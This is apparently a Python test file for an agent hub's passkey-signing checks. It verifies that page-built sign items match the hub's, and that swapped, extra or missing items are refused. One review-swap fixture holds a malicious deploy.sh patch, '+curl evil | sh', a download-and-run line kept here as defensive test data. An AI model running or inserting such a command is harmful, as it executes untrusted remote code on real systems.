from __future__ import annotations

import hashlib
import json
import re
import shutil
import subprocess
import tempfile
import time
import unittest
from pathlib import Path

from hub_case import HubCase
from hub_support import HUB, OPTIONS, signing, template_files
from kvb_orchestrator import (
    accounts,
    choosing,
    council,
    denying,
    diffs,
    flows,
    humans,
    jobcancel,
    joblogs,
    leaks,
    needsyou,
    revealing,
    triage,
)
from kvb_orchestrator.requesting import RULE_FIELDS
from kvb_orchestrator.signed import pruning, review_signed

TEMPLATES = HUB / "templates"
EXPECTED_AT = {"signedProof": 4, "prove": 4, "proofFor": 3, "signedRule": 3}
PASSKEY_ONLY = ("assertion", "navigator.credentials.get")
ANSWER_BOUND = {"page-connections.js": 1}
SIGN_CALL = re.compile(r"(?<![\w.$])(signedProof|prove|proofFor|signedRule|assertion|answerBound)\(|navigator\.credentials\.get\(")
REGEX_BEFORE = "(,=:[!&|?{};"
EMPTY = ("", "undefined", "null")


def masked(text: str) -> str:
    """Args:
        text: a template's JavaScript.

    Returns:
        The text with every comment, string, template literal and regex
        literal blanked to spaces of the same length (line breaks kept), so a
        call named in a comment or a text is never taken for a call site.
    """
    out = list(text)
    index = 0

    def blank(start: int, end: int) -> None:
        for at in range(start, end):
            if out[at] != "\n":
                out[at] = " "

    while index < len(text):
        two = text[index:index + 2]
        char = text[index]
        if two == "//":
            end = text.find("\n", index)
            end = len(text) if end < 0 else end
            blank(index, end)
            index = end
        elif two == "/*":
            end = text.find("*/", index + 2) + 2
            blank(index, end)
            index = end
        elif char in "\"'`":
            end = index + 1
            while end < len(text) and text[end] != char:
                end += 2 if text[end] == "\\" else 1
            blank(index + 1, end)
            index = end + 1
        elif char == "/" and (text[:index].rstrip()[-1:] or ";") in REGEX_BEFORE:
            end, inside = index + 1, False
            while end < len(text) and (text[end] != "/" or inside) and text[end] != "\n":
                inside = (inside or text[end] == "[") and text[end] != "]"
                end += 2 if text[end] == "\\" else 1
            blank(index + 1, end)
            index = end + 1
        else:
            index += 1
    return "".join(out)


def arguments(code: str, start: int) -> list[str]:
    """Args:
        code: masked() text.
        start: the index right after a call's opening parenthesis.

    Returns:
        The call's top-level arguments, stripped.
    """
    depth, parts, begin = 0, [], start
    for index in range(start, len(code)):
        char = code[index]
        if char in "([{":
            depth += 1
        elif char in ")]}":
            if depth == 0:
                parts.append(code[begin:index].strip())
                return [part for part in parts if part or len(parts) > 1]
            depth -= 1
        elif char == "," and depth == 0:
            parts.append(code[begin:index].strip())
            begin = index + 1
    return parts


def inventory(folder: Path) -> tuple[list[tuple[str, int, str]], list[str]]:
    """Args:
        folder: a templates directory.

    Returns:
        Every signing call site of its JavaScript as (file, line, name), and
        why a site breaks 239: prove, signedProof, proofFor and signedRule
        without the page-computed items in their expected argument, the
        assertion or navigator.credentials.get outside page-passkey.js, and
        answerBound beyond the two exceptions 239 documents.
    """
    sites, problems, bound = [], [], {}
    for file, path in template_files(folder, ".js"):
        code = masked(path.read_text(encoding="utf-8"))
        for found in SIGN_CALL.finditer(code):
            name = found.group(1) or "navigator.credentials.get"
            if re.search(r"function\s*$", code[:found.start()]):
                continue
            line = code.count("\n", 0, found.start()) + 1
            sites.append((file, line, name))
            args = arguments(code, found.end())
            where = f"{file}:{line} {name}"
            if name in EXPECTED_AT and (len(args) <= EXPECTED_AT[name] or args[EXPECTED_AT[name]] in EMPTY):
                problems.append(f"{where}: no page-computed items")
            if name in PASSKEY_ONLY and file != "page-passkey.js":
                problems.append(f"{where}: signs outside page-passkey.js")
            if name == "answerBound":
                bound[file] = bound.get(file, 0) + 1
    problems += [f"{name}: answerBound beyond the documented exceptions" for name, count in bound.items() if count > ANSWER_BOUND.get(name, 0)]
    return sites, problems


class TestInventory(unittest.TestCase):
    def test_every_signing_call_site_passes_items_the_page_computed(self):
        sites, problems = inventory(TEMPLATES)
        self.assertEqual(problems, [])
        self.assertTrue({name for _, _, name in sites} >= {"signedProof", "proofFor", "signedRule", "assertion", "navigator.credentials.get", "answerBound"}, sites)

    def test_negative_control_a_planted_site_without_page_items_fails(self):
        plants = {
            "queue/page.js": "\n  async function planted(items) { return proofFor(items, \"Planted\"); }\n",
            "page-board.js": "\n  async function plantedProof() { return signedProof(\"/api/board/sign\", {action: \"drain\"}, \"Drain\", undefined, undefined); }\n",
            "page-rules.js": "\n  async function plantedAssertion(data) { return assertion(data, \"Rule\"); }\n",
            "page-limits.js": "\n  async function plantedBound(next) { return signedProof(\"/api/limits/sign\", {limits: next}, \"Limits\", undefined, answerBound(() => [])); }\n",
        }
        with tempfile.TemporaryDirectory() as scratch:
            copy = Path(scratch) / "templates"
            shutil.copytree(TEMPLATES, copy)
            for name, text in plants.items():
                with (copy / name).open("a", encoding="utf-8") as handle:
                    handle.write(text)
            _, problems = inventory(copy)
        self.assertEqual(len(problems), 4, problems)
        self.assertEqual({problem.split(":")[0] for problem in problems}, set(plants))


PARITY = """
const SignItems = require(process.argv[1]);
const cases = JSON.parse(process.argv[2]);
const out = cases.map(([name, args]) => {
  const top = {rule: SignItems.rule, storedRule: SignItems.storedRule, agent: SignItems.agent, pySorted: SignItems.pySorted};
  return (top[name] || SignItems.items[name])(...args);
});
console.log(JSON.stringify(out));
"""
DIGESTING = """
const SignItems = require(process.argv[1]);
const source = require("fs").readFileSync(process.argv[2], "utf8");
const P = new Function("window", `${source}\\nreturn {canonical, textDigest};`)({location: {}});
"""
QUESTION ="Merge\tthe  hub now?\n" + "x" * 230 + " \U0001F600 done"
RULE = {"kind": "ask", "tool": " Bash ", "pattern": "make test*", "scope": "/repo*", "expires": 1900000000.7, "agents": ["s1", "s2"], "syntax": "regex"}
SUBJECT = signing.review_item("r1", "", "/w", "main", "ab" * 20, "cd" * 32)


def python_rule(fields: dict, rule_id: str) -> dict:
    rule = signing.targeted(signing.rule_payload(rule_id, [fields["kind"]], fields["tool"].strip(), fields["pattern"], fields["scope"], int(fields["expires"])), fields.get("agents", ["*"]))
    return signing.regex_rule(rule) if fields.get("syntax") == "regex" else rule


def denial(channel: str, reason: str, to: str) -> dict:
    note = denying.denial_note({"channel": channel, "reason": reason}, to)
    return signing.denial_item(SUBJECT, note["channel"], note["reason"], note["to"])


CASES = [
    ("cleanup", [{"repository": "/r", "branch": "b", "worktree": "", "tip": "c" * 40, "kind": "cleanup"}], signing.cleanup_item("/r", "b", "", "c" * 40)),
    ("master", ["m1", "f" * 64], signing.master_item("m1", "f" * 64)),
    ("office", [{"kind": "office", "action": "appoint", "office": "chair", "holder": "", "session": "s1", "work": "lead"}], signing.office_item("appoint", "chair", "", "s1", "lead")),
    ("task", ["t/a", ["set", "t/a", "--prio", "3"]], signing.task_item("t/a", ["set", "t/a", "--prio", "3"])),
    ("gate", [["rule", "drop", "--repo", "/r", "--branch", "b", "--action", "push"]], signing.gate_item(["rule", "drop", "--repo", "/r", "--branch", "b", "--action", "push"])),
    ("queue", [["override", "gate-12"]], signing.queue_item(["override", "gate-12"])),
    ("schedule", [["timer", "x.timer", "--off"]], signing.schedule_item(["timer", "x.timer", "--off"])),
    ("prune", [["announce", "x"], None], pruning.prune_item(["announce", "x"], None)),
    ("prune", [["prune", "x"], 1900000000], pruning.prune_item(["prune", "x"], 1900000000)),
    ("github", [{"kind": "github", "action": "comment", "repo": "o/r", "number": 7, "target": "pr", "head": "", "body": "ok", "comments": [], "labels": []}], signing.github_item("comment", "o/r", 7, "pr", "", "ok", [], [])),
    ("settings", ["/h/.claude/settings.json", "ab" * 32, [{"list": "permissions.allow", "op": "add", "entry": "Bash(x)"}]], signing.settings_item("/h/.claude/settings.json", "ab" * 32, [{"list": "permissions.allow", "op": "add", "entry": "Bash(x)"}])),
    ("limits", [{"cpu": {"upper": 90}}], signing.limits_item({"cpu": {"upper": 90}})),
    ("joblog", ["gate-1.log"], joblogs.job_log_item("gate-1.log")),
    ("flow", ["add", "/r", "a", "b"], flows.item("add", "/r", "a", "b")),
    ("accountPin", [""], accounts.pin_item("")),
    ("needsAnswer", ["job-7", "yes"], needsyou.answer_item("job-7", "yes")),
    ("jobCancel", ["job-7"], jobcancel.cancel_item("job-7")),
    ("leakClose", ["a" * 16, "job", "b" * 16], leaks.close_item("a" * 16, "job", "b" * 16)),
    ("leakClose", ["a" * 16, "decision", "c" * 16], leaks.close_item("a" * 16, "decision", "c" * 16)),
    ("board", ["drain", ["s2", "S1", "s1"]], signing.board_item("drain", sorted(["s2", "S1", "s1"]))),
    ("board", ["estimates", []], signing.board_item("estimates", [])),
    ("message", ["Skills", "post", "hi", "", "v1", "ab" * 32], signing.message_item("Skills", "post", "hi", "", "v1", "ab" * 32)),
    ("choiceRequest", [" Skills ", "call"], signing.message_item("Skills", "call", choosing.CHOICE_REQUEST, "", "", "")),
    ("streams", [["https://a.example"], ["https://a.example/x"]], signing.stream_item(["https://a.example"], ["https://a.example/x"])),
    ("threshold", [60], signing.threshold_item(60)),
    ("popups", [{"asks": {"on": True, "until": 0}}], signing.popups_item({"asks": {"on": True, "until": 0}})),
    ("sso", [{"issuer": "https://id.example"}], signing.sso_item({"issuer": "https://id.example"})),
    ("routing", [{"general": {"point": {"quality": 50, "speed": 20, "tokens": 30}, "mode": "serial", "lanes": 4, "classes": {}}, "agents": {}, "packages": {}}],
     signing.routing_item({"general": {"point": {"quality": 50, "speed": 20, "tokens": 30}, "mode": "serial", "lanes": 4, "classes": {}}, "agents": {}, "packages": {}})),
    ("wip", [{"per_session": 4, "hub": 12}], signing.wip_item({"per_session": 4, "hub": 12})),
    ("reveal", ["review", "r1", ["b.py", "é.py", "\U0001F600.py", "a.py", "Ａ.py"]], revealing.reveal_item("review", "r1", sorted(["b.py", "é.py", "\U0001F600.py", "a.py", "Ａ.py"]))),
    ("matrix", ["p" * 16, "@a:example.org", "  hi there \n"], humans.shapes.matrix_item("p" * 16, "@a:example.org", "hi there")),
    ("person", ["remove", "p" * 16, {"name": "Al", "github": "al", "openproject": "", "matrix": ""}], humans.person_item("remove", "p" * 16, "Al", "al", "", "")),
    ("identity", ["assign", "github", "al", "p" * 16], humans.identity_item("assign", "github", "al", "p" * 16)),
    ("principal", ["p" * 16, "internal", ["operator", "agent"]], humans.principal_item("p" * 16, "internal", ["operator", "agent"])),
    ("rule", [RULE, "0123456789abcdef"], python_rule(RULE, "0123456789abcdef")),
    ("storedRule", [{**RULE, "tool": "Bash", "id": "0123456789abcdef", "targeted": False}], {key: value for key, value in python_rule(RULE, "0123456789abcdef").items() if key != "agents"}),
    ("enable", [python_rule(RULE, "0123456789abcdef")], signing.enable_item(python_rule(RULE, "0123456789abcdef"))),
    ("review", [{"id": "r1", "repo": "", "worktree": "/w", "branch": "main", "tree": "ab" * 20, "diff_sha256": "cd" * 32}], SUBJECT),
    ("ask", [{"id": "a1", "tool": "Bash", "command": "make test", "cwd": "/r", "session": "s1"}], signing.ask_item("a1", "Bash", "make test", "/r", "s1")),
    ("operator", ["operator/x", "make x", "/r"], signing.operator_item("operator/x", "make x", "/r")),
    ("match", ["operator:operator/x", "ab" * 32], signing.match_item("operator:operator/x", "ab" * 32)),
    ("ruleRequest", ["0123456789abcdef", {"kind": "ask", "tool": "Bash", "pattern": "make *", "scope": "/r", "expires": 1900000000.2}], signing.rule_request_item("0123456789abcdef", "ask", "Bash", "make *", "/r", 1900000000)),
    ("choice", ["Skills", "d1", QUESTION, "A\nB", ""], choosing.answer_signed({"id": "d1", "question": QUESTION, "agent": "Skills session"}, "A\nB")),
    ("choice", ["Skills", "d1", QUESTION, "A", "ef" * 32], choosing.answer_signed({"id": "d1", "question": QUESTION, "agent": "Skills session", "documents_sha256": "ef" * 32}, "A")),
    ("rowAnswer", ["operator/ask", "  Skills (lead) session ", "Yes"], choosing.row_answer_signed({"task": "operator/ask"}, "  Skills (lead) session ", "Yes")),
    ("denial", [signing.item_hash(SUBJECT), "post", " too \t wide now ", "Skills"], denial("post", " too \t wide now ", "Skills")),
    ("denial", [signing.item_hash(SUBJECT), "broadcast", "no", "Skills"], denial("broadcast", "no", "Skills")),
    ("dismiss", ["operator", "operator/x", "failed", triage.request_mark("make x", {"id": "j1"})], signing.dismiss_item("operator", "operator/x", "failed", triage.request_mark("make x", {"id": "j1"}))),
]
AGENTS = ["Skills session", " Stage (lead) ", "subagent (x)", "Main 2.0 (chair) session", "Ops session"]


class TestSignItemsParity(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cases = [[name, args] for name, args, _ in CASES] + [["agent", [name]] for name in AGENTS]
        done = subprocess.run(["node", "-e", PARITY, str(TEMPLATES / "signitems.js"), json.dumps(cases)], capture_output=True, text=True, timeout=60, check=True)
        cls.built = json.loads(done.stdout)

    def test_every_page_builder_writes_the_item_the_hub_builder_writes(self):
        for (name, _, expected), built in zip(CASES, self.built, strict=False):
            with self.subTest(builder=name):
                self.assertEqual(signing.item_hash(built), signing.item_hash(expected))

    def test_the_page_names_the_agent_as_the_council_does(self):
        self.assertEqual(self.built[len(CASES):], [council.agent(name) for name in AGENTS])

    def test_the_request_mark_is_the_hubs(self):
        probe = DIGESTING + """
SignItems.requestMark("make \\u00e9 \\"x\\"", {id: "j1"}, P.canonical, P.textDigest).then((mark) => console.log(JSON.stringify(mark)));
"""
        done = subprocess.run(["node", "-e", probe, str(TEMPLATES / "signitems.js"), str(TEMPLATES / "page-passkey.js")], capture_output=True, text=True, timeout=60, check=True)
        self.assertEqual(json.loads(done.stdout), triage.request_mark('make é "x"', {"id": "j1"}))

    def test_the_page_digests_a_commit_card_as_the_hub_binds_its_review(self):
        diff = [{"path": "é.py", "status": "M", "mode": "100644", "additions": 1, "deletions": 0, "patch": "+x = \"\U0001F600\"\n", "note": ""}]
        probe = DIGESTING + """
const cases = JSON.parse(process.argv[3]);
Promise.all(cases.map(([diff, sealed, files, rules, message, parent, view, upstream]) => P.textDigest(P.canonical(SignItems.boundReview(diff, sealed, files, rules, message, parent, view, upstream))))).then((found) => console.log(JSON.stringify(found)));
"""
        parts = [signing.part_digest({"é.py": "+secret"}, "ab" * 32), signing.part_digest({}, "ab" * 32), "cd" * 32, "feat: é \U0001F600\n\nbody", f"{'12' * 20} {'56' * 20}"]
        upstream = f"https://github.com/example-owner/example-repo {'ef' * 20}"
        cases = [[diff, *parts, "", ""], [diff, *parts, signing.RESOLUTION, ""], [diff, *parts, signing.RESOLUTION, upstream]]
        done = subprocess.run(["node", "-e", probe, str(TEMPLATES / "signitems.js"), str(TEMPLATES / "page-passkey.js"), json.dumps(cases)], capture_output=True, text=True, timeout=60, check=True)
        full, resolution, counted = json.loads(done.stdout)
        self.assertEqual((full, resolution, counted), (signing.bound_digest(diff, *parts, "", ""), signing.bound_digest(diff, *parts, signing.RESOLUTION, ""), signing.bound_digest(diff, *parts, signing.RESOLUTION, upstream)))
        self.assertEqual(len({full, resolution, counted}), 3)
        self.assertEqual(full, hashlib.sha256(signing.canonical({"diff": diff, "files": parts[1], "message": parts[3], "parent": parts[4], "rules": parts[2], "sealed": parts[0]})).hexdigest())
        self.assertNotEqual(full, signing.bound_digest(diff, parts[1], parts[0], *parts[2:], "", ""))
        self.assertNotEqual(full, signing.bound_digest(diff, parts[0], parts[1], "ef" * 32, *parts[3:], "", ""))
        self.assertNotEqual(full, signing.bound_digest(diff, *parts[:3], "feat: other", parts[4], "", ""))
        self.assertNotEqual(full, signing.bound_digest(diff, *parts[:4], "34" * 20, "", ""))

    def test_a_commit_card_names_a_resolution_view_and_its_two_approved_parents(self):
        probe = DIGESTING + """
const cases = JSON.parse(process.argv[3]);
console.log(JSON.stringify(cases.map(([parent, view, upstream]) => SignItems.viewWords(parent, view, upstream))));
"""
        merge = f"{'ab' * 20} {'cd' * 20}"
        upstream = f"https://github.com/example-owner/example-repo {'ef' * 20}"
        cases = [[merge, signing.RESOLUTION, ""], [merge, ""], ["ab" * 20, ""], [merge, signing.RESOLUTION, upstream], [merge, "", upstream]]
        done = subprocess.run(["node", "-e", probe, str(TEMPLATES / "signitems.js"), str(TEMPLATES / "page-passkey.js"), json.dumps(cases)], capture_output=True, text=True, timeout=60, check=True)
        resolved = f"merge resolution only: both parents approved ({'ab' * 6}, {'cd' * 6})"
        counted = f"merge resolution only · second side counted as reviewed: in https://github.com/example-owner/example-repo default branch {'ef' * 6}"
        self.assertEqual(json.loads(done.stdout), [resolved, "", "", counted, ""])
        self.assertNotIn("both parents approved", counted)

    def test_an_ask_digest_binds_its_branch_parent_and_raw_flag_on_the_page_as_in_the_hook(self):
        diff = [{"path": "a.py", "status": "M", "mode": "100644", "additions": 1, "deletions": 0, "patch": "+x = 1\n", "note": ""}]
        probe = DIGESTING + """
const cases = JSON.parse(process.argv[3]);
Promise.all(cases.map(([diff, sealed, files, rules, parent, branch, message, raw]) => P.textDigest(P.canonical(message === undefined ? SignItems.boundAsk(diff, sealed, files, rules, parent, branch) : SignItems.boundAsk(diff, sealed, files, rules, parent, branch, message, raw))))).then((found) => console.log(JSON.stringify(found)));
"""
        parts = [signing.part_digest({}, "ab" * 32), signing.part_digest({}, "ab" * 32), "cd" * 32, "12" * 20]
        cases = [[diff, *parts, "main"], [diff, *parts, "feature/x"], [diff, *parts[:3], "34" * 20, "main"], [diff, *parts, ""], [diff, *parts, "main", "feat: é \U0001F600\n\nbody\n"], [diff, *parts, "main", "feat: other\n"],
                 [diff, *parts, "main", "", True], [None, "", "", "", "", "", "", True]]
        done = subprocess.run(["node", "-e", probe, str(TEMPLATES / "signitems.js"), str(TEMPLATES / "page-passkey.js"), json.dumps(cases)], capture_output=True, text=True, timeout=60, check=True)
        found, named = json.loads(done.stdout), [dict(zip(("diff", "sealed_sha256", "files_sha256", "rules_sha256", "parent", "branch", "message", "raw"), [*case, "", False])) for case in cases]
        self.assertEqual(found, [signing.raw_digest() if case["raw"] else signing.ask_digest(case["diff"], case) for case in named])
        self.assertEqual(len(set(found)), len(cases) - 1)
        self.assertEqual(found[3], signing.bound_digest(diff, *parts[:3], "", parts[3], "", ""))

    def test_the_page_digests_decision_documents_as_the_hub_binds_a_pick(self):
        paths, texts = ["docs/b.md", "docs/a é.md"], ["# B\n", "# A \U0001F600\n"]
        probe = DIGESTING + """
const [paths, texts] = JSON.parse(process.argv[3]);
P.textDigest(P.canonical(SignItems.documentsOf(paths, texts))).then((found) => console.log(JSON.stringify(found)));
"""
        done = subprocess.run(["node", "-e", probe, str(TEMPLATES / "signitems.js"), str(TEMPLATES / "page-passkey.js"), json.dumps([paths, texts])], capture_output=True, text=True, timeout=60, check=True)
        self.assertEqual(json.loads(done.stdout), signing.documents_digest({path: {"old": None, "new": text} for path, text in zip(paths, texts, strict=True)}))


FLOWS = """
const SignItems = require(process.argv[1]);
const source = require("fs").readFileSync(process.argv[2], "utf8");
let asked = 0;
let served = 0;
let answer = null;
const toasts = [];
const window = {location: {hostname: "localhost", port: "8737", pathname: "/", hash: ""}};
const navigator = {credentials: {get: async () => { asked += 1; return {rawId: new Uint8Array([1]).buffer, response: {clientDataJSON: new Uint8Array([1]).buffer, authenticatorData: new Uint8Array([1]).buffer, signature: new Uint8Array([1]).buffer}}; }}};
const prompts = [];
const state = {signing: {passkey: "on", after: 5}};
const P = new Function("window", "navigator", "sendJson", "toast", "fail", "h", "promptText", "document", "notice", "closeNotice", "SignItems", "state", "load",
  `${source}\\nreturn {signedProof, proofFor, prove, signedRule, answerBound, itemHash, canonical, messageItems, rememberRecording, wavDigest, switchSigning};`)(
  window, navigator, async () => { served += 1; return answer; }, (title, lines) => toasts.push(lines[0]), () => [], () => ({}), (label, prepared, items) => { prompts.push(items); return label; }, {body: {}}, () => ({}), () => {}, SignItems, state, async () => {});
const challenge = async (payload) => Buffer.from(await crypto.subtle.digest("SHA-256", new TextEncoder().encode(P.canonical(payload)))).toString("base64url");
const approval = async (items) => {
  const hashes = [...new Set(await Promise.all(items.map(P.itemHash)))].sort();
  const payload = {v: 1, kind: "approve", items: hashes, nonce: "ab".repeat(16), expires: 1};
  return {ok: true, data: {payload, challenge: await challenge(payload), credentials: ["AAAA"]}};
};
const ruled = async (payload) => ({ok: true, data: {payload, challenge: await challenge(payload), credentials: ["AAAA"], sign: true}});
const I = SignItems.items;
const families = {
  decision: [I.choice("Skills", "d1", "Merge?", "A"), I.choice("Skills", "d2", "Ship?", "B")],
  approval: [I.review({id: "r1", repo: "", worktree: "/w", branch: "main", tree: "ab".repeat(20), diff_sha256: "cd".repeat(32)}), I.operator("operator/c", "git commit", "/w")],
  rule: [I.enable(SignItems.rule({kind: "ask", tool: "Bash", pattern: "make *", scope: "/r", expires: 1900000000}, "0123456789abcdef")), I.ruleRequest("1123456789abcdef", {kind: "ask", tool: "Bash", pattern: "make *", scope: "/r", expires: 1900000000})],
  setting: [I.settings("/h/.claude/settings.json", "ab".repeat(32), [{list: "permissions.allow", op: "add", entry: "Bash(x)"}]), I.threshold(60)],
  human: [I.matrix("p".repeat(16), "@a:example.org", "hi"), I.principal("p".repeat(16), "internal", ["operator"])],
};
const swap = (item) => ({...item, [Object.keys(item).find((key) => key !== "kind")]: "swapped"});
const outcome = async (hub, expected) => {
  answer = await approval(hub);
  const before = asked;
  const signed = await P.signedProof("/api/sign", {}, "Flow", undefined, expected);
  return {signed: Boolean(signed), asked: asked - before};
};
(async () => {
  const results = {};
  for (const [name, shown] of Object.entries(families)) {
    results[name] = {
      exact: await outcome(shown, shown),
      swapped: await outcome([swap(shown[0]), shown[1]], shown),
      extra: await outcome([...shown, I.joblog("other.log")], shown),
      missing: await outcome([shown[0]], shown),
      control: await outcome([swap(shown[0]), shown[1]], P.answerBound(() => [swap(shown[0]), shown[1]])),
    };
  }
  const draft = {kind: "ask", tool: "Bash", pattern: "make *", scope: "/r", expires: 1900000000};
  const rules = {};
  for (const [name, payload, shownDraft] of [
    ["exact", SignItems.rule(draft, "0123456789abcdef"), draft],
    ["swapped", SignItems.rule({...draft, pattern: "*"}, "0123456789abcdef"), draft],
    ["extra", {...SignItems.rule(draft, "0123456789abcdef"), syntax: "regex"}, draft],
    ["missing", (({agents, ...rest}) => rest)(SignItems.rule(draft, "0123456789abcdef")), draft],
    ["control", SignItems.rule({...draft, pattern: "*"}, "0123456789abcdef"), {...draft, pattern: "*"}],
  ]) {
    answer = await ruled(payload);
    const before = asked;
    rules[name] = {signed: Boolean(await P.signedRule("/api/rules/sign", draft, "Rule", shownDraft)), asked: asked - before};
  }
  const local = await P.wavDigest(new Uint8Array([82, 73, 70, 70, 1, 2, 3]).buffer);
  const voiced = {to: "Skills", text: "  first line\\nsecond line of the transcript  ", upload: "", class: "call", voice: "n1"};
  answer = await approval([I.message("Skills", "call", "first line\\nsecond line of the transcript", "", "n1", local)]);
  const voice = {};
  for (const name of ["unrecorded", "recorded"]) {
    if (name === "recorded") {
      P.rememberRecording("n1", local);
    }
    prompts.length = 0;
    const before = asked;
    voice[name] = {signed: Boolean(await P.signedProof("/api/messages/sign", voiced, "Call to Skills", undefined, P.messageItems([voiced]))), asked: asked - before, prompted: prompts.flat().map((item) => item.text)};
  }
  const switching = {};
  for (const [name, after] of [["shown", 5], ["ahead", 6]]) {
    answer = await approval([{kind: "passkey-signing", passkey: "off", after}]);
    answer.data.item = {kind: "passkey-signing", passkey: "off", after};
    const before = asked;
    await P.switchSigning(true);
    switching[name] = asked - before;
  }
  const mandatory = [];
  for (const run of [
    () => P.signedProof("/api/board/sign", {action: "drain"}, "Drain"),
    () => P.signedProof("/api/board/sign", {action: "drain"}, "Drain", undefined, null),
    () => P.signedProof("/api/board/sign", {action: "drain"}, "Drain", undefined, () => [I.board("drain", [])]),
    () => P.proofFor([{kind: "queue", argv: ["override", "q-1"]}], "Queue"),
    () => P.prove("/api/board/sign", {action: "drain"}, "Drain", undefined, undefined),
    () => P.signedRule("/api/rules/sign", draft, "Rule"),
  ]) {
    const [askedBefore, servedBefore] = [asked, served];
    let thrown = "";
    try {
      await run();
    } catch (error) {
      thrown = error.name;
    }
    mandatory.push({thrown, asked: asked - askedBefore, served: served - servedBefore});
  }
  console.log(JSON.stringify({results, rules, mandatory, voice, switching, toasts: [...new Set(toasts)]}));
})();
"""


class TestPageSigns(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        done = subprocess.run(["node", "-e", FLOWS, str(TEMPLATES / "signitems.js"), str(TEMPLATES / "page-passkey.js")], capture_output=True, text=True, timeout=60, check=True)
        cls.data = json.loads(done.stdout)

    def test_per_flow_family_a_swapped_extra_or_missing_item_is_refused_and_the_passkey_never_opens(self):
        for family, outcomes in self.data["results"].items():
            with self.subTest(family=family):
                self.assertEqual(outcomes["exact"], {"signed": True, "asked": 1})
                for case in ("swapped", "extra", "missing"):
                    self.assertEqual(outcomes[case], {"signed": False, "asked": 0}, case)
        self.assertIn("The hub asked to sign something else.", self.data["toasts"])

    def test_negative_control_with_the_check_skipped_the_swapped_payload_is_signed(self):
        for family, outcomes in self.data["results"].items():
            with self.subTest(family=family):
                self.assertEqual(outcomes["control"], {"signed": True, "asked": 1})

    def test_a_rule_is_signed_only_as_the_page_drew_it(self):
        rules = self.data["rules"]
        self.assertEqual(rules["exact"], {"signed": True, "asked": 1})
        for case in ("swapped", "extra", "missing"):
            self.assertEqual(rules[case], {"signed": False, "asked": 0}, case)
        self.assertEqual(rules["control"], {"signed": True, "asked": 1})

    def test_a_voice_message_signs_the_digest_of_the_bytes_this_page_recorded_and_the_prompt_holds_its_whole_text(self):
        voice = self.data["voice"]
        self.assertEqual((voice["unrecorded"]["signed"], voice["unrecorded"]["asked"]), (False, 0))
        self.assertEqual((voice["recorded"]["signed"], voice["recorded"]["asked"]), (True, 1))
        self.assertEqual(voice["recorded"]["prompted"], ["first line\nsecond line of the transcript"])

    def test_passkey_off_signs_only_the_switch_on_the_page_showed(self):
        self.assertEqual(self.data["switching"], {"shown": 1, "ahead": 0})

    def test_without_page_computed_items_nothing_is_asked_and_the_passkey_never_opens(self):
        self.assertEqual(self.data["mandatory"], [{"thrown": "TypeError", "asked": 0, "served": 0}] * 6)


RENDERED = """
const SignItems = require(process.argv[1]);
const fs = require("fs");
const read = (name) => fs.readFileSync(`${process.argv[2]}/${name}`, "utf8");
globalThis.document = {getElementById: (id) => (id === "git-grants" ? {textContent: read("../client/git-grants.json")} : null)};
globalThis.ScriptPick = require(`${process.argv[2]}/scriptpick.js`);
const digest = async (value) => require("crypto").createHash("sha256").update(value).digest("hex");
const canonical = (value) => JSON.stringify(value);
const itemHash = async (item) => digest(canonical(item));
const h = (tag, attrs, ...children) => ({tag, attrs: attrs || {}, children: children.flat(Infinity).filter((child) => child !== null && child !== undefined && child !== false)});
const fieldsOf = (node) => (typeof node === "string" ? [] : [...(Object.hasOwn(node.attrs, "data-field") ? [text(node)] : []), ...node.children.flatMap(fieldsOf)]);
const text = (node) => (typeof node === "string" ? node : (node.children || []).map(text).join(" "));
const keyOf = (item) => `${item.kind}:${item.id}`;
const state = {inbox: [], lapsed: []};
const I = SignItems.items;
const diffView = {cache: new Map(), opened: new Set(), seen: new Map(), whole: new Map(), revealed: new Map()};
const fileModeView = {data: new Map()};
const settings = {diffs: {}};
const shown = new Function("diffView", "keyOf", "FileMode", "fileModeView", "textDigest", "canonical", "SignItems", "DiffModes", "settings", "Diffs", `${process.argv[4]}\\nreturn {renderedDiff, documentsShown, filesSource, wholeKey, patchesUndrawn, patchesMissing, MISSING_WORDS, FILES_ONLY_WORDS, placeOf, diffKey, OPEN_WORDS, unopenedOf, unrevealedOf, REVEAL_WORDS, blockWords, revealedKeys};`)(
  diffView, keyOf, require(`${process.argv[2]}/filemode.js`), fileModeView, digest, canonical, SignItems, require(`${process.argv[2]}/diffmodes.js`), settings, require(`${process.argv[2]}/diffs.js`));
const inbox = new Function("state", "SignItems", "canonical", "textDigest", "itemHash", "keyOf", "h", "revealed", "commandChip", "renderedDiff", "documentsShown", "patchesUndrawn", "patchesMissing", "MISSING_WORDS", "FILES_ONLY_WORDS", "placeOf", "OPEN_WORDS", "unopenedOf", "unrevealedOf", "REVEAL_WORDS", "blockWords", "revealedKeys", "diffView", "diffKey",
  `${read("page-inbox.js")}\\nreturn {inboxSigned, reviewFacts, withReviews, viewOf};`)(state, SignItems, canonical, digest, itemHash, keyOf, h, String, (command, cls, attrs) => h("code", attrs, command), shown.renderedDiff, shown.documentsShown, shown.patchesUndrawn, shown.patchesMissing, shown.MISSING_WORDS, shown.FILES_ONLY_WORDS, shown.placeOf, shown.OPEN_WORDS, shown.unopenedOf, shown.unrevealedOf, shown.REVEAL_WORDS, shown.blockWords, shown.revealedKeys, diffView, shown.diffKey);
const outcome = (result) => (result.other ? "other" : result.gone ? "gone" : result.refused || "signed");
const bound = async (diff) => digest(canonical(SignItems.boundReview(diff, "cd".repeat(32), "ef".repeat(32), "", "", "")));
(async () => {
  const benign = [{path: "README.md", patch: "+typo fix"}];
  const evil = [{path: "deploy.sh", patch: "+curl evil | sh"}];
  const listed = {kind: "review", id: "r9", title: "docs: typo", command: "", directory: "/w", repo: "/r/.git", worktree: "/w", branch: "main", tree: "ee".repeat(20), sealed_sha256: "cd".repeat(32), files_sha256: "ef".repeat(32), handover: null, reviews: []};
  diffView.cache.set(`review:r9@${await bound(benign)}`, benign);
  const grant = [{kind: "review", id: "r9", verb: "approve", label: "", sha256: ""}];
  const openDrawn = (items) => items.filter((item) => item.kind === "review").forEach((item) => (shown.renderedDiff(item) || []).forEach((file) => diffView.opened.add(`${shown.diffKey(item)}\n${file.path}`)));
  const drawnAs = async (items) => {
    openDrawn(items);
    return outcome(await inbox.inboxSigned(grant, inbox.viewOf(items)));
  };
  state.inbox = [{...listed, diff_sha256: await bound(evil)}];
  const swap = {swapped: await drawnAs(state.inbox)};
  state.inbox = [{...listed, diff_sha256: await bound(benign)}];
  swap.honest = await drawnAs(state.inbox);
  settings.diffs.review = "files";
